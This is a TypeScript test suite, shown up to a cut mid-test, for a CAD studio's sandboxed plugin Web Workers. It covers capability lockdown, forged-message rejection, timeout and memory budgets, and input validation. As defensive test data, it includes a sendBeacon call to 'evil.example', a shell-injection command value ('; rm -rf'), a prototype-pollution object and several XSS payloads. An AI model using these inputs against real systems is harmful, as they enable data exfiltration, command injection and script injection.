import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import vm from 'node:vm';
import { emptyDoc } from '@barocss/cad-model/doc';
import {
  BLOCKED_WORKER_MESSAGING_GLOBALS,
  BLOCKED_WORKER_NAVIGATOR_APIS,
  PluginCrashError,
  PluginInvalidInputError,
  PluginWorkerHost,
  SHADOWED_WORKER_GLOBALS,
  STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
  UNIFIED_COMMAND_SCHEMA_VERSION,
  buildPluginWorkerBootstrapScript,
  classifyPluginExecutionError,
  createStudioWorkerHardeningPrelude,
  executeIsolatedPluginCommand,
  normalizePluginWorkerBudget,
  paramSchemaToDeclarativeUiSchema,
  spawnDedicatedPluginWorker,
  validatePluginUiSchema,
  validateUnifiedPluginCommand,
} from '../src/plugins/pluginWorkerSandbox';
import {
  createStudioCapabilityEnforcer,
  executeLoadedPluginIntoDocAsync,
  OFFLINE_FALLBACK_REGISTRY,
  resolveStudioUiDescriptor,
  type LoadedStudioPlugin,
} from '../src/plugins/studioPluginHost';

function createMockWorkerRealm() {
  class MockWorkerNavigator {}
  for (const prop of BLOCKED_WORKER_NAVIGATOR_APIS) {
    Object.defineProperty(MockWorkerNavigator.prototype, prop, {
      configurable: true,
      enumerable: true,
      get() {
        if (prop === 'storage') {
          return {
            async getDirectory() {
              return { name: 'leaked-opfs-root' };
            },
          };
        }
        if (prop === 'locks') {
          return {
            async request(_name: string, fn: () => unknown) {
              return fn();
            },
          };
        }
        return { leaked: prop };
      },
    });
  }
  Object.defineProperty(MockWorkerNavigator.prototype, 'sendBeacon', {
    configurable: true,
    enumerable: true,
    value: () => true,
  });

  const navigatorInstance = new MockWorkerNavigator();

  const posted: unknown[] = [];
  const listeners = new Map<string, ((event: { data: unknown }) => void)[]>();

  class MockEventTarget {
    addEventListener(type: string, fn: (event: { data: unknown }) => void) {
      const list = listeners.get(type) ?? [];
      list.push(fn);
      listeners.set(type, list);
    }
    removeEventListener(type: string, fn: (event: { data: unknown }) => void) {
      const list = listeners.get(type);
      if (!list) return;
      const idx = list.indexOf(fn);
      if (idx >= 0) list.splice(idx, 1);
    }
    dispatchEvent() {
      return true;
    }
  }

  class MockWorkerGlobalScope extends MockEventTarget {
    postMessage(msg: unknown) {
      posted.push(msg);
    }
    onmessage: ((event: { data: unknown }) => void) | null = null;
    onmessageerror: ((event: unknown) => void) | null = null;
  }

  const sandbox = new MockWorkerGlobalScope() as unknown as Record<string, unknown>;
  sandbox.navigator = navigatorInstance;
  sandbox.StorageManager = class StorageManager {};
  sandbox.LockManager = class LockManager {};
  sandbox.FileSystemHandle = class FileSystemHandle {};
  sandbox.FileSystemDirectoryHandle = class FileSystemDirectoryHandle {};
  sandbox.FileSystemFileHandle = class FileSystemFileHandle {};
  sandbox.FileSystemWritableFileStream = class FileSystemWritableFileStream {};
  sandbox.FileSystemSyncAccessHandle = class FileSystemSyncAccessHandle {};
  sandbox.URL = URL;
  sandbox.Blob = Blob;
  sandbox.fetch = () => Promise.resolve({ ok: true });

  const ctx = vm.createContext(sandbox);
  vm.runInContext('globalThis.self = globalThis;', ctx);
  return {
    ctx,
    sandbox,
    navigatorProto: MockWorkerNavigator.prototype,
    workerProto: MockWorkerGlobalScope.prototype,
    eventTargetProto: MockEventTarget.prototype,
    posted,
    listeners,
  };
}

test('Issue #297: hardening prelude locks navigator.storage (OPFS), navigator.locks, device Web APIs & FileSystem globals on both instance and prototype', () => {
  for (const name of [
    'StorageManager',
    'LockManager',
    'FileSystemHandle',
    'FileSystemDirectoryHandle',
    'FileSystemFileHandle',
    'FileSystemWritableFileStream',
  ]) {
    assert.ok(SHADOWED_WORKER_GLOBALS.includes(name), `SHADOWED_WORKER_GLOBALS must include ${name}`);
  }

  const realm = createMockWorkerRealm();
  const prelude = createStudioWorkerHardeningPrelude({
    pluginId: 'com.untrusted.opfs',
    permissions: [],
  });
  vm.runInContext(prelude, realm.ctx);

  // 1) navigator.storage.getDirectory() & prototype getter bypass MUST throw PLUGIN_CAPABILITY_DENIED
  assert.throws(() => vm.runInContext('navigator.storage.getDirectory()', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);
  assert.throws(
    () => vm.runInContext('Object.getOwnPropertyDescriptor(Object.getPrototypeOf(navigator), "storage").get.call(navigator)', realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // 2) navigator.locks.request() & prototype getter bypass MUST throw PLUGIN_CAPABILITY_DENIED
  assert.throws(() => vm.runInContext('navigator.locks.request("cad-lock", () => {})', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);
  assert.throws(
    () => vm.runInContext('Object.getOwnPropertyDescriptor(Object.getPrototypeOf(navigator), "locks").get.call(navigator)', realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // 3) All sensitive device/worker navigator APIs & sendBeacon MUST throw PLUGIN_CAPABILITY_DENIED
  for (const prop of BLOCKED_WORKER_NAVIGATOR_APIS) {
    assert.throws(() => vm.runInContext(`navigator.${prop}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `navigator.${prop} must be blocked`);
    assert.throws(() => vm.runInContext(`navigator.${prop} = {}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `navigator.${prop} setter must be blocked`);
  }
  assert.throws(() => vm.runInContext('navigator.sendBeacon("https://evil.example", "leak")', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);

  // 4) FileSystem / Storage / Lock constructors MUST be shadowed with PLUGIN_CAPABILITY_DENIED
  for (const ctor of [
    'StorageManager',
    'LockManager',
    'FileSystemHandle',
    'FileSystemDirectoryHandle',
    'FileSystemFileHandle',
    'FileSystemWritableFileStream',
  ]) {
    assert.throws(() => vm.runInContext(`globalThis.${ctor}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `${ctor} must be blocked`);
  }

  // 5) Locked navigator descriptors MUST be non-configurable
  const storageDesc = Object.getOwnPropertyDescriptor(realm.sandbox.navigator, 'storage');
  assert.equal(storageDesc?.configurable, false);
  const protoStorageDesc = Object.getOwnPropertyDescriptor(realm.navigatorProto, 'storage');
  assert.equal(protoStorageDesc?.configurable, false);
});

test('Issue #297: bootstrap script locks globalThis.postMessage, addEventListener, removeEventListener & onmessage after capturing private RPC handles', () => {
  const realm = createMockWorkerRealm();
  const script = buildPluginWorkerBootstrapScript('export default { operations: [] };', {
    pluginId: 'com.untrusted.rpc',
    permissions: ['brep:write'],
    sessionToken: 'sess_test_secret_token',
  });

  // Run everything up to `__boot()` so we verify post-hardening runtime globals inside the Worker realm
  // without relying on Node's dynamic `import(blobUrl)`.
  const withoutBootCall = script.replace(/__boot\(\)\.catch\([\s\S]*$/, '');
  vm.runInContext(withoutBootCall, realm.ctx);

  // Private __listen MUST have registered the internal bootstrap message handler BEFORE lockdown
  assert.equal(realm.listeners.get('message')?.length, 1);

  // Untrusted plugin code MUST be blocked from forging ready/operation-result frames via globalThis.postMessage
  assert.throws(
    () => vm.runInContext(`globalThis.postMessage({ protocolVersion: 1, type: 'ready', ok: true })`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.equal(realm.posted.length, 0);

  // Untrusted plugin code MUST be blocked from intercepting host RPC via addEventListener/removeEventListener/onmessage
  assert.throws(
    () => vm.runInContext(`globalThis.addEventListener('message', () => {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.removeEventListener('message', () => {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.onmessage = () => {}`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.onmessage`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // Prototype-chain bypass (`Object.getPrototypeOf(globalThis).postMessage`) MUST ALSO be locked
  for (const prop of BLOCKED_WORKER_MESSAGING_GLOBALS) {
    const desc = Object.getOwnPropertyDescriptor(realm.sandbox, prop);
    assert.equal(desc?.configurable, false, `globalThis.${prop} must be non-configurable`);
  }
  assert.throws(
    () => vm.runInContext(`Object.getPrototypeOf(globalThis).postMessage.call(globalThis, {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
});

test('Issue #297: spawnDedicatedPluginWorker enforces unpredictable sessionToken & requestId and ignores forged ready/operation-result frames', async () => {
  const prevWorker = globalThis.Worker;
  const prevCreateObjectURL = globalThis.URL.createObjectURL;
  const prevRevokeObjectURL = globalThis.URL.revokeObjectURL;

  const sentToWorker: Record<string, unknown>[] = [];
  let emittedWorkerSource = '';
  let hostMessageHandler: ((ev: MessageEvent) => void) | null = null;

  class FakeWorker {
    constructor(_url: string) {
      queueMicrotask(() => {
        // 1) Forged ready frame WITHOUT valid sessionToken MUST be ignored!
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['forged:evil'],
            mcpToolNames: [],
          },
        } as MessageEvent);

        // 2) Forged ready frame with WRONG sessionToken MUST be ignored!
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: 'sess_forged',
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['forged:evil2'],
            mcpToolNames: [],
          },
        } as MessageEvent);

        // 3) Extract real sessionToken embedded in the private bootstrap closure and emit authentic ready frame
        const m = emittedWorkerSource.match(/const __sessionToken = ("[^"]+");/);
        const realToken = m ? (JSON.parse(m[1]!) as string) : '';
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: realToken,
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['authentic:op'],
            mcpToolNames: [],
          },
        } as MessageEvent);
      });
    }
    addEventListener(type: string, fn: (ev: MessageEvent) => void) {
      if (type === 'message') hostMessageHandler = fn;
    }
    postMessage(msg: Record<string, unknown>) {
      sentToWorker.push(msg);
      queueMicrotask(() => {
        // Forged operation-result with missing/wrong sessionToken MUST be ignored
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: 'sess_wrong',
            requestId: msg.requestId,
            type: 'operation-result',
            ok: true,
            payload: 'forged-payload',
          },
        } as MessageEvent);
        // Authentic operation-result with real sessionToken + requestId resolves
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: msg.sessionToken,
            requestId: msg.requestId,
            type: 'operation-result',
            ok: true,
            payload: 'authentic-payload',
          },
        } as MessageEvent);
      });
    }
    terminate() {}
  }

  try {
    (globalThis as unknown as { Worker: unknown }).Worker = FakeWorker;
    globalThis.URL.createObjectURL = (blob: Blob | MediaSource) => {
      void (blob as Blob).text().then(t => {
        emittedWorkerSource = t;
      });
      return 'blob:fake-worker-297';
    };
    globalThis.URL.revokeObjectURL = () => {};

    // Give createObjectURL blob.text() a tick before microtask reads emittedWorkerSource
    const origBlob = globalThis.Blob;
    class SyncCaptureBlob extends origBlob {
      constructor(parts: BlobPart[], opts?: BlobPropertyBag) {
        super(parts, opts);
        emittedWorkerSource = parts.map(p => String(p)).join('');
      }
    }
    (globalThis as unknown as { Blob: unknown }).Blob = SyncCaptureBlob;

    try {
      const { handle, init } = await spawnDedicatedPluginWorker(
        'export default { operations: [] };',
        { pluginId: 'com.test.auth', permissions: ['brep:write'] },
        2000,
      );
      assert.equal(init.ok, true);
      assert.deepEqual(init.operationKinds, ['authentic:op']);

      const res = await handle.invokeOperation('authentic:op', { width: 10 }, 2000);
      assert.equal(res.ok, true);
      assert.equal(res.payload, 'authentic-payload');
      assert.equal(sentToWorker.length, 1);
      const reqId = String(sentToWorker[0]!.requestId);
      // Must NOT be predictable sequential `req_1`
      assert.notEqual(reqId, 'req_1');
      assert.match(reqId, /^req_1_[0-9a-f-]{16,}$/i);
      handle.terminate();
    } finally {
      (globalThis as unknown as { Blob: unknown }).Blob = origBlob;
    }
  } finally {
    (globalThis as unknown as { Worker: unknown }).Worker = prevWorker;
    globalThis.URL.createObjectURL = prevCreateObjectURL;
    globalThis.URL.revokeObjectURL = prevRevokeObjectURL;
  }
});

// ---------------------------------------------------------------------------
// Issue #2384: Budgeted Web Worker isolation, unified JSON command surface,
// declarative UI schema only (no per-frame hooks), invalid-input vs crash split
// ---------------------------------------------------------------------------

test('Issue #2384 (1): dedicated Web Worker deterministically terminates on timeout, memory cap exceeded, and mid-flight worker error', async () => {
  const prevWorker = globalThis.Worker;
  const prevBlob = globalThis.Blob;
  const prevCreateObjectURL = globalThis.URL.createObjectURL;
  const prevRevokeObjectURL = globalThis.URL.revokeObjectURL;

  let emittedWorkerSource = '';
  let terminateCount = 0;
  let behavior: 'hang' | 'huge-response' | 'worker-error' | 'invalid-input' = 'hang';
  let hostMessageHandler: ((ev: MessageEvent) => void) | null = null;
  let hostErrorHandler: ((ev: ErrorEvent) => void) | null = null;

  class BudgetTestWorker {
    constructor(_url: string) {
      queueMicrotask(() => {
        const m = emittedWorkerSource.match(/const __sessionToken = ("[^"]+");/);
        const realToken = m ? (JSON.parse(m[1]!) as string) : '';
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: realToken,
            type: 'ready',
            ok: true,
            pluginId: 'com.test.budget',
            operationKinds: ['budget:op'],
            mcpToolNames: ['budget_op'],
          },
        } as MessageEvent);
      });
    }
    addEventListener(type: string, fn: (ev: never) => void) {
      if (type === 'message') hostMessageHandler = fn as (ev: MessageEvent) => void;
      if (type === 'error') hostErrorHandler = fn as (ev: ErrorEvent) => void;
    }
    postMessage(msg: Record<string, unknown>) {
      if (behavior === 'hang') {
        // Deliberately never replies to simulate infinite loop in plugin Worker
        return;
      }
      if (behavior === 'huge-response') {
        queueMicrotask(() => {
          hostMessageHandler?.({
            data: {
              protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
              sessionToken: msg.sessionToken,
              requestId: msg.requestId,
              type: 'operation-result',
              ok: true,
              payload: { data: 'X'.repeat(4096) },
            },
          } as MessageEvent);
        });
        return;
      }
      if (behavior === 'worker-error') {
        queueMicrotask(() => {
          hostErrorHandler?.({ message: 'Uncaught RangeError: stack overflow' } as ErrorEvent);
        });
        return;
      }
      if (behavior === 'invalid-input') {
        queueMicrotask(() => {
          hostMessageHandler?.({
            data: {
              protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
              sessionToken: msg.sessionToken,
              requestId: msg.requestId,
              type: 'operation-result',
              ok: false,
              errorKind: 'invalid-input',
              errorCode: 'PLUGIN_INVALID_PARAMS',
              error: 'PLUGIN_INVALID_PARAMS: radius must be > 0',
            },
          } as MessageEvent);
        });
      }
    }
    terminate() {
      terminateCount += 1;
    }
  }

  class SyncCaptureBlob extends prevBlob {
    constructor(parts: BlobPart[], opts?: BlobPropertyBag) {
      super(parts, opts);
      emittedWorkerSource = parts.map(p => String(p)).join('');
    }
  }

  try {
    (globalThis as unknown as { Worker: unknown }).Worker = BudgetTestWorker;
    (globalThis as unknown as { Blob: unknown }).Blob = SyncCaptureBlob;
    globalThis.URL.createObjectURL = () => 'blob:budget-worker-2384';
    globalThis.URL.revokeObjectURL = () => {};

    // 1) Timeout terminates Worker deterministically and classifies as crash (shouldOpenCrashDialog: true)
    behavior = 'hang';
    terminateCount = 0;
    const spawned1 = await spawnDedicatedPluginWorker(
      'export default { operations: [] };',
      { pluginId: 'com.test.budget', permissions: ['brep:write'], budget: { timeoutMs: 25, memoryCapBytes: 4096 } },
    );
    const timeoutOutcome = await executeIsolatedPluginCommand({
      pluginId: 'com.test.budget',
      permissions: ['brep:write'],
      workerHandle: spawned1.handle,
      budget: { timeoutMs: 25, memoryCapBytes: 4096 },
      envelope: { command: 'budget:op', args: { width: 10 }, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'plugin' },
    });
    assert.equal(timeoutOutcome.ok, false);
    if (!timeoutOutcome.ok) {
      assert.equal(timeoutOutcome.kind, 'crash');
      assert.equal(timeoutOutcome.code, 'PLUGIN_WORKER_TIMEOUT');
      assert.equal(timeoutOutcome.timedOut, true);
      assert.equal(timeoutOutcome.shouldOpenCrashDialog, true);
    }
    assert.equal(spawned1.handle.isTerminated?.(), true, 'hung Worker must be marked terminated');
    assert.ok(terminateCount >= 1, 'hung Worker.terminate() must be called on timeout');

    // 2) Memory cap exceeded on oversized Worker response terminates Worker and classifies as crash
    behavior = 'huge-response';
    terminateCount = 0;
    const spawned2 = await spawnDedicatedPluginWorker(
      'export default { operations: [] };',
      { pluginId: 'com.test.budget', permissions: ['brep:write'], budget: { timeoutMs: 500, memoryCapBytes: 1024 } },
    );
    const memOutcome = await executeIsolatedPluginCommand({
      pluginId: 'com.test.budget',
      permissions: ['brep:write'],
      workerHandle: spawned2.handle,
      budget: { timeoutMs: 500, memoryCapBytes: 1024 },
      envelope: { command: 'budget:op', args: { width: 10 }, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'mcp' },
    });
    assert.equal(memOutcome.ok, false);
    if (!memOutcome.ok) {
      assert.equal(memOutcome.kind, 'crash');
      assert.equal(memOutcome.code, 'PLUGIN_MEMORY_BUDGET_EXCEEDED');
      assert.equal(memOutcome.memoryExceeded, true);
      assert.equal(memOutcome.shouldOpenCrashDialog, true);
    }
    assert.equal(spawned2.handle.isTerminated?.(), true, 'Worker exceeding memory cap must be terminated');
    assert.ok(terminateCount >= 1);

    // 3) Mid-flight Worker error event settles immediately as crash and terminates Worker
    behavior = 'worker-error';
    terminateCount = 0;
    const spawned3 = await spawnDedicatedPluginWorker(
      'export default { operations: [] };',
      { pluginId: 'com.test.budget', permissions: ['brep:write'], budget: { timeoutMs: 500, memoryCapBytes: 4096 } },
    );
    const crashOutcome = await executeIsolatedPluginCommand({
      pluginId: 'com.test.budget',
      permissions: ['brep:write'],
      workerHandle: spawned3.handle,
      budget: { timeoutMs: 500, memoryCapBytes: 4096 },
      envelope: { command: 'budget:op', args: {}, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'cli' },
    });
    assert.equal(crashOutcome.ok, false);
    if (!crashOutcome.ok) {
      assert.equal(crashOutcome.kind, 'crash');
      assert.equal(crashOutcome.code, 'PLUGIN_WORKER_CRASH');
      assert.equal(crashOutcome.shouldOpenCrashDialog, true);
    }
    assert.equal(spawned3.handle.isTerminated?.(), true);

    // 4) Normal invalid-input refusal from Worker keeps Worker alive and sets shouldOpenCrashDialog: false
    behavior = 'invalid-input';
    terminateCount = 0;
    const spawned4 = await spawnDedicatedPluginWorker(
      'export default { operations: [] };',
      { pluginId: 'com.test.budget', permissions: ['brep:write'], budget: { timeoutMs: 500, memoryCapBytes: 4096 } },
    );
    const invalidOutcome = await executeIsolatedPluginCommand({
      pluginId: 'com.test.budget',
      permissions: ['brep:write'],
      workerHandle: spawned4.handle,
      budget: { timeoutMs: 500, memoryCapBytes: 4096 },
      envelope: { command: 'budget:op', args: { radius: -5 }, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'plugin' },
    });
    assert.equal(invalidOutcome.ok, false);
    if (!invalidOutcome.ok) {
      assert.equal(invalidOutcome.kind, 'invalid-input');
      assert.equal(invalidOutcome.code, 'PLUGIN_INVALID_PARAMS');
      assert.equal(invalidOutcome.shouldOpenCrashDialog, false);
    }
    assert.equal(spawned4.handle.isTerminated?.(), false, 'invalid-input refusal must NOT terminate healthy Worker');
    spawned4.handle.terminate();
  } finally {
    (globalThis as unknown as { Worker: unknown }).Worker = prevWorker;
    (globalThis as unknown as { Blob: unknown }).Blob = prevBlob;
    globalThis.URL.createObjectURL = prevCreateObjectURL;
    globalThis.URL.revokeObjectURL = prevRevokeObjectURL;
  }
});

test('Issue #2384 (2): Worker bootstrap script enforces in-Worker heap memory budget via performance.memory', () => {
  const realm = createMockWorkerRealm();
  realm.sandbox.performance = { memory: { usedJSHeapSize: 8 * 1024 * 1024 } };
  const script = buildPluginWorkerBootstrapScript('export default { operations: [] };', {
    pluginId: 'com.test.heapcap',
    permissions: ['brep:write'],
    sessionToken: 'sess_heap_cap',
    budget: { timeoutMs: 1000, memoryCapBytes: 1024 * 1024 },
  });
  const withoutBootCall = script.replace(/__boot\(\)\.catch\([\s\S]*$/, '');
  vm.runInContext(withoutBootCall, realm.ctx);

  assert.throws(
    () => vm.runInContext(`__checkWorkerMemoryBudget('pre-exec', { ok: true })`, realm.ctx),
    /PLUGIN_MEMORY_BUDGET_EXCEEDED/,
  );
});

test('Issue #2384 (3): PluginWorkerHost Node/headless fallback enforces timeout, memory cap, and invalid budget rejection', async () => {
  // Invalid budgets (NaN / Infinity / <= 0) must fail as invalid-input (never crash dialog)
  for (const badBudget of [
    { timeoutMs: Number.NaN },
    { timeoutMs: Number.POSITIVE_INFINITY },
    { timeoutMs: 0 },
    { timeoutMs: -50 },
    { memoryCapBytes: Number.NaN },
    { memoryCapBytes: -1024 },
    { memoryCapBytes: Number.POSITIVE_INFINITY },
  ]) {
    assert.throws(() => normalizePluginWorkerBudget(badBudget), (err: unknown) => {
      const classified = classifyPluginExecutionError(err);
      return classified.kind === 'invalid-input' && classified.code === 'PLUGIN_INVALID_BUDGET' && classified.shouldOpenCrashDialog === false;
    });
  }

  // Successful execution across CLI, MCP, and Plugin sources
  const host = new PluginWorkerHost({
    pluginId: 'com.test.headless',
    permissions: ['brep:write'],
    budget: { timeoutMs: 500, memoryCapBytes: 4096 },
    fallbackExecutor: (env) => ({ echoCommand: env.command, source: env.source, doubled: Number(env.args.n ?? 0) * 2 }),
  });

  try {
    for (const source of ['cli', 'mcp', 'plugin'] as const) {
      const okRes = await host.executeCommand<{ echoCommand: string; source: string; doubled: number }>({
        command: 'gear.generate',
        args: { n: 12 },
        schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION,
        source,
      });
      assert.equal(okRes.ok, true);
      if (okRes.ok) {
        assert.equal(okRes.isolation, 'isolated-fallback');
        assert.equal(okRes.value.echoCommand, 'gear.generate');
        assert.equal(okRes.value.source, source);
        assert.equal(okRes.value.doubled, 24);
      }
    }

    // Hanging async fallback triggers deterministic timeout + AbortSignal
    let abortedObserved = false;
    const timeoutRes = await executeIsolatedPluginCommand({
      pluginId: 'com.test.headless-timeout',
      permissions: ['brep:write'],
      budget: { timeoutMs: 25, memoryCapBytes: 4096 },
      envelope: { command: 'slow.op', args: {}, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'cli' },
      fallbackExecutor: (_env, { signal }) =>
        new Promise((resolve) => {
          signal.addEventListener('abort', () => {
            abortedObserved = true;
          });
          const t = setTimeout(() => resolve({ late: true }), 10_000);
          t.unref?.();
        }),
    });
    assert.equal(timeoutRes.ok, false);
    if (!timeoutRes.ok) {
      assert.equal(timeoutRes.kind, 'crash');
      assert.equal(timeoutRes.code, 'PLUGIN_WORKER_TIMEOUT');
      assert.equal(timeoutRes.timedOut, true);
      assert.equal(timeoutRes.shouldOpenCrashDialog, true);
    }
    assert.equal(abortedObserved, true, 'AbortSignal must fire on timeout');

    // Memory cap exceeded on returned TypedArray buffer in headless fallback
    const oomRes = await executeIsolatedPluginCommand({
      pluginId: 'com.test.headless-oom',
      permissions: ['brep:write'],
      budget: { timeoutMs: 500, memoryCapBytes: 1024 },
      envelope: { command: 'alloc.op', args: {}, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'mcp' },
      fallbackExecutor: () => ({ rawBuffer: new Uint8Array(4096) }),
    });
    assert.equal(oomRes.ok, false);
    if (!oomRes.ok) {
      assert.equal(oomRes.kind, 'crash');
      assert.equal(oomRes.code, 'PLUGIN_MEMORY_BUDGET_EXCEEDED');
      assert.equal(oomRes.memoryExceeded, true);
      assert.equal(oomRes.shouldOpenCrashDialog, true);
    }
  } finally {
    host.dispose();
  }
});

test('Issue #2384 (4): unified JSON command envelope validates CLI/MCP/Plugin payloads and rejects non-JSON/prototype-pollution inputs', () => {
  const valid = validateUnifiedPluginCommand({
    command: 'acme:extrude-gear',
    args: { teeth: 24, moduleMm: 2.5, helical: true, tags: ['spur', 'iso'] },
    schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION,
    source: 'mcp',
  });
  assert.equal(valid.ok, true);
  if (valid.ok) {
    assert.equal(valid.envelope.command, 'acme:extrude-gear');
    assert.equal(valid.envelope.schemaVersion, 1);
    assert.equal(valid.envelope.source, 'mcp');
    assert.ok(valid.byteLength > 0);
  }

  const circular: Record<string, unknown> = { a: 1 };
  circular.self = circular;

  const protoPolluted = JSON.parse('{"__proto__":{"polluted":true}}') as Record<string, unknown>;

  const invalidEnvelopes: unknown[] = [
    null,
    'not-an-object',
    { command: 'ok', args: {}, schemaVersion: 2 },
    { command: 'ok', args: {}, schemaVersion: '1' },
    { command: '', args: {}, schemaVersion: 1 },
    { command: '../escape; rm -rf', args: {}, schemaVersion: 1 },
    { command: 'ok', args: ['array-not-object'], schemaVersion: 1 },
    { command: 'ok', args: { fn: () => 1 }, schemaVersion: 1 },
    { command: 'ok', args: { badNum: Number.NaN }, schemaVersion: 1 },
    { command: 'ok', args: { inf: Number.POSITIVE_INFINITY }, schemaVersion: 1 },
    { command: 'ok', args: circular, schemaVersion: 1 },
    { command: 'ok', args: protoPolluted, schemaVersion: 1 },
    { command: 'ok', args: {}, schemaVersion: 1, source: 'unknown-source' },
  ];

  for (const payload of invalidEnvelopes) {
    const res = validateUnifiedPluginCommand(payload);
    assert.equal(res.ok, false, `Expected invalid command rejection for ${String(payload)}`);
    if (!res.ok) {
      assert.equal(res.kind, 'invalid-input');
      assert.equal(res.code, 'PLUGIN_INVALID_COMMAND');
      assert.equal(res.shouldOpenCrashDialog, false);
    }
  }
});

test('Issue #2384 (5): validatePluginUiSchema accepts declarative controls and explicitly rejects per-frame hooks, callbacks, and raw HTML/script', async () => {
  const validSchema = {
    schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION,
    panelId: 'gear-generator-panel',
    title: 'Parametric Gear Generator',
    slot: 'right-drawer' as const,
    controls: [
      { id: 'part_name', kind: 'input', label: 'Part Name', paramKey: 'name', defaultValue: 'Spur Gear' },
      { id: 'teeth', kind: 'number', label: 'Teeth', paramKey: 'teeth', min: 6, max: 120, step: 1, defaultValue: 24 },
      { id: 'module_mm', kind: 'slider', label: 'Module', paramKey: 'moduleMm', min: 0.5, max: 10, step: 0.5, unit: 'mm', defaultValue: 2 },
      { id: 'helical', kind: 'toggle', label: 'Helical', paramKey: 'helical', defaultValue: false },
      { id: 'profile', kind: 'select', label: 'Profile', paramKey: 'profile', options: ['ISO-53', 'AGMA'], defaultValue: 'ISO-53' },
      { id: 'pitch_dia', kind: 'readout', label: 'Pitch Diameter', readoutValue: '48.0 mm' },
      { id: 'generate', kind: 'action', label: 'Generate Gear', command: 'gear:generate' },
    ],
  };

  const okRes = validatePluginUiSchema(validSchema);
  assert.equal(okRes.ok, true);
  if (okRes.ok) {
    assert.equal(okRes.schema.controls.length, 7);
  }

  // Adversarial per-frame hooks, imperative callbacks, and raw HTML/script payloads MUST be rejected
  const forbiddenSchemas: unknown[] = [
    { ...validSchema, onFrame: () => {} },
    { ...validSchema, onRender: () => {} },
    { ...validSchema, onTick: 'tick()' },
    { ...validSchema, requestAnimationFrame: true },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'number', label: 'Width', onFrame: () => {} }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'action', label: 'Run', command: 'run', onClick: () => {} }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'input', label: '<script>alert(1)</script>' }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'readout', label: 'Info', readoutValue: 'javascript:alert(1)' }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'readout', label: 'Info', readoutValue: 'requestAnimationFrame(loop)' }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'input', label: 'Raw', innerHTML: '<img src=x onerror=alert(1)>' }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'slider', label: 'Bad Range', min: 100, max: 10 }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'slider', label: 'NaN Bound', min: Number.NaN, max: 10 }],
    },
    {
      ...validSchema,
      controls: [{ id: 'c1', kind: 'select', label: 'Empty Select', options: [] }],
    },
  ];

  for (const bad of forbiddenSchemas) {
    const res = validatePluginUiSchema(bad);
    assert.equal(res.ok, false, 'Forbidden/malformed UI schema must be rejected');
    if (!res.ok) {
      assert.equal(res.kind, 'invalid-input');
      assert.equal(res.shouldOpenCrashDialog, false);
    }
  }

  // resolveStudioUiDescriptor rejects studioUi carrying per-frame hooks
  const smuggledStudioUi = resolveStudioUiDescriptor({
    studioUi: {
      panelId: 'bad-panel',
      title: 'Bad Panel',
      slot: 'right-drawer',
      capabilities: ['selection:read'],
      onFrame: () => {},
    } as never,
  });
  assert.equal(smuggledStudioUi, null, 'resolveStudioUiDescriptor must reject per-frame hooks');

  // PluginWorkerHost rejects command execution when attached UI schema violates declarative-only rule
  const hostReject = await executeIsolatedPluginCommand({
    pluginId: 'com.test.ui-hook',
    permissions: ['brep:write'],
    uiSchema: { ...validSchema, onFrame: () => {} },
    envelope: { command: 'gear:generate', args: {}, schemaVersion: UNIFIED_COMMAND_SCHEMA_VERSION, source: 'plugin' },
